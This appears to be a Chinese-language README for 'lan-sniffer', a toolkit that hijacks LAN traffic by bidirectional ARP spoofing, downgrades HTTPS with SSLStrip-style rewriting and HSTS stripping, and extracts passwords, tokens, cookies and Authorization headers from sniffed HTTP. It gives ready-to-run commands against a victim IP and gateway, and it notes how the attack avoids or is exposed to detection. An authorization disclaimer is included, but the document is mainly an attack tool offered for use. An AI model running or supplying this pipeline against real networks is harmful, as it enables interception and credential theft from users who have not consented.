# lan-sniffer —— 局域网流量劫持与凭据抓取工具包

> ⚠️ **仅限授权安全评估、教学演示与自有网络测试使用。** 对他人网络或设备实施
> ARP 欺骗、流量劫持与口令抓取在多数司法辖区属于违法行为。使用前必须获得
> 目标网络所有者及使用者的明确书面授权。

## 功能概览

四段流水线，从「把流量引过来」到「把口令抓下来」：

| 阶段 | 模块 | 作用 |
|---|---|---|
| 1. 流量劫持 | `lankit/arp_spoof.py` | ARP 双向欺骗，把目标流量引到本机 |
| 2. 协议降级 | `lankit/downgrade.py` | SSLStrip 式 HTTPS→HTTP 降级 + HSTS 剥离 |
| 3. 明文抓取 | `lankit/sniffer.py` | 抓 HTTP 明文，重组 TCP 流提取口令 |
| 4. 结果输出 | `lankit/report.py` | CSV / JSON / TXT 三种格式汇总 |

## 目录结构

```
lan-sniffer/
├── run.py              一站式入口（ARP 欺骗 + 降级 + 嗅探一条龙）
├── lankit/
│   ├── __init__.py
│   ├── utils.py        接口/MAC/子网工具 + 凭据正则
│   ├── arp_spoof.py    ARP 双向欺骗（scapy 实现 + 纯手工报文兜底）
│   ├── downgrade.py    SSLStrip 代理（https→http 改写 + HSTS 剥离）
│   ├── sniffer.py      HTTP 明文嗅探 + TCP 流重组 + 凭据提取
│   └── report.py       报告输出
├── tests/
│   └── test_offline.py 9 项离线单测
└── requirements.txt
```

## 安装

```bash
pip install scapy           # 实时抓包 + ARP 欺骗（必需）
pip install psutil          # 网卡/IP 解析（可选，缺省降级）
```

Linux 下 ARP 欺骗与抓包需要 **root 权限**：

```bash
sudo sysctl net.ipv4.ip_forward=1    # 开启 IP 转发（否则目标断网）
```

## 快速上手

### 一条龙（推荐）

```bash
sudo python run.py \
  --target 192.168.1.100 \
  --gateway 192.168.1.1 \
  --iface eth0 \
  -v
```

运行后按 `Ctrl+C` 停止，会自动恢复 ARP 映射并写报告到 `output/`。

### 分步执行

```bash
# 1. 只做 ARP 欺骗（流量引过来，自己用 tcpdump/wireshark 看）
sudo python -c "
from lankit.arp_spoof import ArpSpoofer
s = ArpSpoofer('eth0', verbose=True)
s.start('192.168.1.100', '192.168.1.1')
import time; time.sleep(60); s.stop()
"

# 2. 只跑降级代理
python -c "
from lankit.downgrade import SSLStripProxy
p = SSLStripProxy(8080, verbose=True); p.start()
import time; time.sleep(60); p.stop()
"

# 3. 只跑嗅探
sudo python -c "
from lankit.sniffer import HttpSniffer
from lankit.report import write_report, print_summary
s = HttpSniffer('eth0', host_filter='', verbose=True)
s.start()
import time; time.sleep(60); s.stop()
print_summary(s.credentials)
write_report(s.credentials, 'output')
"
```

## 关键参数

| 参数 | 说明 |
|---|---|
| `--target` | 目标 IP（受害者） |
| `--gateway` | 网关 IP |
| `--iface` | 本机网卡（留空自动探测） |
| `--listen-port` | 降级代理端口，默认 8080 |
| `--host-filter` | 只抓含此关键字的 Host |
| `--interval` | ARP 欺骗发包间隔，默认 2 秒 |
| `--no-spoof` | 本机已是网关时跳过欺骗 |
| `--no-downgrade` | 只抓现有明文，不做降级 |
| `--out` | 报告输出目录，默认 `output/` |

## 技术要点

### 1. ARP 双向欺骗

ARP 无认证，任何主机都能广播「某 IP 的 MAC 是我」。双向欺骗需要两条应答：

- **目标 ← 网关**：向目标声称「网关 MAC = 本机」，截获目标的出网流量
- **网关 ← 目标**：向网关声称「目标 MAC = 本机」，截获回程流量

`build_arp_reply()` 手工构造了完整的 28 字节 ARP 应答报文（不用 scapy 也能发），
`ArpSpoofer` 则用 scapy 的 `srp` 自动解析双方 MAC 并持续发包。

**必须开启 IP 转发**，否则本机截获流量后不转发，目标直接断网（等于 DoS）。

### 2. HTTPS 降级（SSLStrip）

三个动作：

1. **代理式降级**：目标访问 `http://site`，本机代其用 HTTPS 连真实站点，
   再把内容以 HTTP 明文回给目标
2. **链接改写**：把响应里的 `https://` 全部改成 `http://`
3. **HSTS 剥离**：删掉 `Strict-Transport-Security` 响应头

**现实局限（必须知道）**：现代浏览器的 **HSTS preload 列表**（内置在
Chrome/Firefox 里）让 `google.com`、`facebook.com` 等主流站点**首次访问就强制
HTTPS**，纯 SSLStrip 对这些站点无效。有效范围是：未预载 HSTS 的站点、内网
系统、老式客户端（IoT、嵌入式设备）。对预载 HSTS 的站点需要配合
`sslstrip+` 的域名变体（`wwwexample.com`）或降级 TLS 版本，成功率依然有限。

### 3. 口令抓取

抓取经过本机 `:80` 的 TCP 流量，按四元组 `(src, dst, sport, dport)` 重组流，
从中解析 HTTP 请求头 + 请求体，用正则提取：

- 表单口令：`password=xxx`、`passwd=xxx`
- 用户名：`username=xxx`、`user=xxx`
- Token/Session：`token=`、`sessionid=`、`api_key=`
- 认证头：`Authorization: Basic xxx`、`Authorization: Bearer xxx`
- Cookie：`Cookie: ...`、`Set-Cookie: ...`

### 4. 防检测与恢复

- **恢复**：`restore()` 会把真实 ARP 映射广播回去，停止欺骗后目标恢复正常
- **痕迹**：ARP 欺骗本身不留日志（纯链路层），但目标设备的 ARP 缓存异常
  能被 `arpwatch`、IDS 检测到；降级代理和抓包只读不写，不落盘除非你保存报告

## 校验状态

- ✅ 9/9 离线单测通过（凭据提取、Basic 认证、HSTS 剥离、https→http 改写、
  ARP 报文构造、MAC 转换、子网展开、格式化、脱敏）
- ✅ 端到端验证：模拟 HTTP 明文登录流量 → 正确提取 `admin / Admin@123`
- ⚠️ 实时抓包与 ARP 欺骗需在 Linux + root + scapy 环境实测

## 免责声明

本工具仅供授权的网络安全测试、教学与防御研究。使用者须确保拥有目标网络与
设备的合法授权，并遵守所在地法律法规。因滥用本工具导致的任何后果由使用者
自行承担。
